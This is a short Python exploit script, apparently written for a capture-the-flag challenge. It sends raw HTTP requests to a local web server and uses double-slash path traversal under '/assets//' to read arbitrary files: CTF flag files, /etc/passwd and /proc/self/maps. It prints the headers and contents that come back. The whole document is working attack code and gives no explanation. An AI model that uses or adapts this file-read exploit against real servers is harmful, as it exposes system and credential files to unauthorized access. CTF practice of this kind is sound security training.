import socket, sys

HOST = '127.0.0.1'
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 9001

paths = [
    '/assets//home/folly/ctf/flag4j/pure_http_public/flag.txt',
    '/assets//home/folly/ctf/flag4j/pure_http_public/flag_2.txt',
    '/assets//etc/passwd',
    '/assets//proc/self/maps',
]

for p in paths:
    s = socket.create_connection((HOST, PORT), timeout=5)
    req = 'GET %s HTTP/1.1\r\nHost: x\r\n\r\n' % p
    s.sendall(req.encode())
    data = b''
    while True:
        chunk = s.recv(65536)
        if not chunk:
            break
        data += chunk
    s.close()
    head, _, body = data.partition(b'\r\n\r\n')
    print('==== %s ====' % p)
    print(head.decode(errors='replace'))
    print(body.decode(errors='replace')[:800])
    print()
